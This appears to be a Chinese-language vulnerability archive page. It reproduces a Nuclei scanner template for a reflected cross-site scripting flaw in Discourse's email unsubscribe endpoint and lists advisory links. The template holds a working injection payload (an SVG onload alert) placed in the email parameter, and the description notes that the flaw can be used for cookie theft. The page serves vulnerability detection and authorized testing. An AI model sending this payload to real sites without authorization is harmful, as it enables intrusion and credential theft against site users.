---
title: 'discourse-xss: Discourse - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: discourse
product: Discourse
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/discourse-xss.yaml
biupoc_url: https://poc.biu.life/ti/S8SbwX8Dx-JwLYxDtvxGbdtSkN3-WKSLPOsrZuGd5adwgUbpyzoIUeCSdMTG6GS-LbPn0CUKh7twUFBxoMK5_g
references:
- https://infosecwriteups.com/256-bounty-xss-via-web-cache-poisoning-in-discourse-594d5961555e
- https://www.sentinelone.com/vulnerability-database/cve-2026-27740/
- https://hackerone.com/reports/333507
- https://meta.discourse.org/t/mitigate-xss-attacks-with-content-security-policy/104243
- https://www.cybersecurity-help.cz/vdb/SB20250716118
- https://github.com/discourse/discourse/security/advisories/GHSA-cx83-5p6x-9qh9
- https://cert.kenet.or.ke/cve-2024-47772-discourse-cross-site-scripting-xss
- https://www.sentinelone.com/vulnerability-database/cve-2026-32243/
- https://www.ameeba.com/blog/cve-2025-48954-cross-site-scripting-vulnerability-in-discourse-social-login/
- https://www.sentinelone.com/vulnerability-database/cve-2026-32273/
- https://cve.org/CVERecord?id=CVE-2026-32273
- https://hossted.com/knowledge-base/newsflash/communication-and-collaboration/communication/discourse-xss-vulnerability-via-user-full-name-rendering/
- https://www.sentinelone.com/vulnerability-database/cve-2026-27154/
- https://github.com/discourse/discourse/security
---

# discourse-xss: Discourse - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/S8SbwX8Dx-JwLYxDtvxGbdtSkN3-WKSLPOsrZuGd5adwgUbpyzoIUeCSdMTG6GS-LbPn0CUKh7twUFBxoMK5_g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Discourse
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Discourse contains a cross-site scripting vulnerability. An attacker can execute arbitrary script and thus steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: discourse-xss

info:
  name: Discourse - Cross-Site Scripting
  author: madrobot
  severity: high
  description: Discourse contains a cross-site scripting vulnerability. An attacker can execute arbitrary script and thus steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://www.cvedetails.com/vulnerability-list/vendor_id-20185/product_id-57316/opxss-1/Discourse-Discourse.html
    - https://github.com/discourse/discourse/security/advisories/GHSA-xhmc-9jwm-wqph
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 1
  tags: xss,discourse,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/email/unsubscribed?email=test@gmail.com%27\%22%3E%3Csvg/onload=alert(/xss/)%3E'

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "<svg/onload=alert(/xss/)>"
        part: body

      - type: word
        words:
          - "text/html"
        part: header
# digest: 4a0a00473045022100cdc566df280517b436c2957add8b02cfd25ab0eaeb84b2b85e214f88ee8c216c02204f05c6862c61f962eed3bf93e19830c80a52a578f3abc8d61b860ab032f955f3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_discourse-xss-discourse-cross-site-scripting.yaml`](../../pocs/2025/2025_discourse-xss-discourse-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/discourse-xss.yaml
- https://infosecwriteups.com/256-bounty-xss-via-web-cache-poisoning-in-discourse-594d5961555e
- https://www.sentinelone.com/vulnerability-database/cve-2026-27740/
- https://hackerone.com/reports/333507
- https://meta.discourse.org/t/mitigate-xss-attacks-with-content-security-policy/104243
- https://www.cybersecurity-help.cz/vdb/SB20250716118
- https://github.com/discourse/discourse/security/advisories/GHSA-cx83-5p6x-9qh9
- https://cert.kenet.or.ke/cve-2024-47772-discourse-cross-site-scripting-xss
- https://www.sentinelone.com/vulnerability-database/cve-2026-32243/
- https://www.ameeba.com/blog/cve-2025-48954-cross-site-scripting-vulnerability-in-discourse-social-login/
- https://www.sentinelone.com/vulnerability-database/cve-2026-32273/
- https://cve.org/CVERecord?id=CVE-2026-32273
- https://hossted.com/knowledge-base/newsflash/communication-and-collaboration/communication/discourse-xss-vulnerability-via-user-full-name-rendering/
- https://www.sentinelone.com/vulnerability-database/cve-2026-27154/
- https://github.com/discourse/discourse/security
